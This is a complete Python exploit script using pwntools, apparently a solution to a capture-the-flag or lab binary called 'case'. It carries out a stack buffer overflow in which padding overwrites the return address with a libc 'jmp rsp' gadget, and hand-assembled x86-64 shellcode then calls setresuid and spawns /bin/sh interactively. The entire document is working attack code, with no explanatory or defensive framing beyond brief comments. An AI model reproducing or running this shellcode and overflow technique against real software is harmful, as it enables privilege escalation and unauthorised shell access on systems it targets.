#!/usr/bin/env python3
from pwn import *

exe = context.binary = ELF("./case", checksec=False)

# Executable stack + ASLR off. jmp rsp trampoline => no need to leak/guess a stack addr.
jmp_rsp = 0x7ffff7c00000 + 0x3f916    # libc: jmp rsp  (0x7ffff7c3f916)

sc  = b"\x48\x31\xff\x66\xbf\xf9\x03"                  # xor rdi,rdi ; mov di,0x3f9
sc += b"\x48\x89\xfe\x48\x89\xfa"                      # rsi=rdi ; rdx=rdi
sc += b"\xb0\x75\x0f\x05"                              # al=117 setresuid ; syscall
sc += b"\x48\x31\xd2\x52"                              # rdx=0 ; push 0
sc += b"\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53"  # /bin//sh ; push
sc += b"\x48\x89\xe7\x52\x57\x48\x89\xe6"              # rdi=rsp ; push0 ; push rdi ; rsi=rsp
sc += b"\x48\x31\xc0\xb0\x3b\x0f\x05"                  # rax=59 execve ; syscall

payload  = b"A" * 88          # fill buffer[rbp-0x50] + saved rbp
payload += p64(jmp_rsp)       # RIP -> jmp rsp
payload += sc                 # rsp lands here -> shellcode runs

p = process("./case")
p.sendlineafter(b"Enter credentials: ", payload)
p.interactive()
